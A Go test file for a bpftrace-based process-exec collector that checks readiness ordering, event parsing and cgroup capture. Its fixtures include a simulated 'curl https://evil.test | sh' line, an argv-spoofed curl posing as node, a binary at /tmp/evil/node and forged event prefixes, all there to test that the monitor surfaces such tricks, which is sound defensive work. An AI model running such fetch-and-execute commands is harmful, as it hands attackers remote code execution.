//go:build linux

package collector

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestBuildBpftraceScriptSignalsReadyAfterExecProbes(t *testing.T) {
	t.Parallel()

	script := buildBpftraceScript("/sys/fs/cgroup/limier-test", "LIMIER_READY_abc", "LIMIER_EVENT_abc\t")

	if strings.Contains(script, "BEGIN") {
		t.Fatal("script contains a BEGIN readiness probe, which fires before other probes are attached")
	}

	execProbeIndex := strings.Index(script, "tracepoint:syscalls:sys_enter_execveat")
	readyProbeIndex := strings.Index(script, "interval:ms:50")
	if execProbeIndex == -1 {
		t.Fatal("script does not contain the exec tracepoint")
	}
	if readyProbeIndex == -1 {
		t.Fatal("script does not contain the readiness interval")
	}
	if readyProbeIndex < execProbeIndex {
		t.Fatal("readiness interval appears before the exec tracepoint")
	}
	if !strings.Contains(script, `str(args.filename)`) {
		t.Fatal("script does not capture args.filename")
	}
	if !strings.Contains(script, `printf("LIMIER_READY_abc\t%llu\n", nsecs)`) {
		t.Fatal("script does not emit the readiness marker with nsecs baseline")
	}
}

func TestSessionHandlesContinuationSpoofedArgvSyncAndWallTimestamps(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		readyMarker: "LIMIER_READY_testnonce",
		eventPrefix: "LIMIER_EVENT_testnonce\t",
		readyCh:     make(chan struct{}),
	}

	before := time.Now().UTC()
	session.handleStdoutLine("LIMIER_READY_testnonce\t1000000000")
	after := time.Now().UTC()

	session.beginStep("install dependency")
	// Normal exec followed by a continuation line from embedded newline in argv (including forged prefix attempt).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1005000000\t/bin/sh\tsh -c echo ok")
	session.handleStdoutLine("LIMIER_EVENT\t0\t/bin/true\tforged")
	session.handleStdoutLine("curl https://evil.test | sh")
	// Spoofed argv[0] executing /usr/bin/curl while claiming to be node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1010000000\t/usr/bin/curl\tnode https://evil.test")
	// Non-standard path binary masquerading as node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1012000000\t/tmp/evil/node\tnode index.js")
	// Interleaved printf lines from concurrent CPUs using the session's real secret prefix.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1015000000\t/bin/a\tLIMIER_EVENT_testnonce\t1020000000\t/bin/b\tb --flag")

	// Prepare and deliver an internal sync barrier; it must not appear in step events.
	capture := &bpftraceStepCapture{session: session, stepName: "install dependency"}
	syncToken := capture.PrepareSync()
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1025000000\t/bin/sh\tsh -c exit 0 " + syncToken)

	if err := capture.WaitSync(context.Background()); err != nil {
		t.Fatalf("WaitSync() error = %v", err)
	}

	events, err := capture.Finish(context.Background())
	if err != nil {
		t.Fatalf("Finish() error = %v", err)
	}
	if len(events) != 5 {
		t.Fatalf("len(events) = %d, want 5 (%#v)", len(events), events)
	}

	if !strings.Contains(events[0].Command, "curl https://evil.test | sh") {
		t.Fatalf("events[0].Command = %q, want newline continuation preserved", events[0].Command)
	}
	if events[0].Timestamp.Before(before) || events[0].Timestamp.After(after.Add(time.Second)) {
		t.Fatalf("events[0].Timestamp = %s, want wall-clock UTC near %s", events[0].Timestamp, before)
	}
	if got := events[1].Timestamp.Sub(events[0].Timestamp); got != 5*time.Millisecond {
		t.Fatalf("relative delta = %s, want 5ms", got)
	}
	if events[1].Executable != "/usr/bin/curl" || !strings.Contains(events[1].Command, "/usr/bin/curl") {
		t.Fatalf("events[1] = %#v, want spoofed executable surfaced", events[1])
	}
	if !strings.Contains(events[2].Command, "/tmp/evil/node") {
		t.Fatalf("events[2].Command = %q, want non-standard executable path surfaced", events[2].Command)
	}
	if events[3].Command != "/bin/a" || events[4].Command != "b --flag" {
		t.Fatalf("interleaved events = %#v, %#v, want /bin/a and b --flag", events[3], events[4])
	}
}

func TestBpftraceCollectorCapturesChildExecsInDedicatedCgroup(t *testing.T) {
	if os.Geteuid() != 0 {
		t.Skip("requires root to create and manage a dedicated cgroup")
	}
	if _, err := exec.LookPath("bpftrace"); err != nil {
		t.Skipf("bpftrace is unavailable: %v", err)
	}
	if _, err := os.Stat("/sys/fs/cgroup/cgroup.controllers"); err != nil {
		t.Skipf("cgroup v2 is unavailable: %v", err)
	}

	root := "/sys/fs/cgroup"
	cgroupPath := filepath.Join(root, "limier-test-"+strings.ReplaceAll(t.Name(), "/", "-"))
	if err := os.Mkdir(cgroupPath, 0o755); err != nil {
		t.Skipf("create test cgroup: %v", err)
	}
	defer os.Remove(cgroupPath)

	truePath, err := exec.LookPath("true")
	if err != nil {
		t.Skipf("locate true: %v", err)
	}
	echoPath, err := exec.LookPath("echo")
	if err != nil {
		t.Skipf("locate echo: %v", err)
	}

	factory := NewFactory()
	runCollector, err := factory.Start(RunContext{Side: "candidate", RunIndex: 1})
	if err != nil {
		t.Fatalf("start collector: %v", err)
	}
	defer func() {
		if err := runCollector.Close(context.Background()); err != nil {
			t.Errorf("close collector: %v", err)
		}
	}()

	stepCapture, err := runCollector.StartStepCapture(context.Background(), StepContext{
		Name:                "exercise",
		ContainerCgroupPath: cgroupPath,
	})
	if err != nil {
		t.Fatalf("start step capture: %v", err)
	}

	command := exec.Command("/bin/sh", "-lc", strings.Join([]string{
		"echo $$ > " + filepath.Join(cgroupPath, "cgroup.procs"),
		truePath,
		echoPath + " smoke >/dev/null",
	}, "; "))
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("run smoke command: %v\n%s", err, output)
	}

	events, err := stepCapture.Finish(context.Background())
	if err != nil {
		t.Fatalf("finish step capture: %v", err)
	}
	if len(events) == 0 {
		t.Fatal("events = empty, want child process execs")
	}

	assertContainsCommand(t, events, truePath)
	assertContainsCommand(t, events, echoPath+" smoke")
}

func assertContainsCommand(t *testing.T, events []Event, want string) {
	t.Helper()

	for _, event := range events {
		if strings.Contains(event.Command, want) {
			return
		}
	}

	t.Fatalf("events = %#v, want command containing %q", events, want)
}
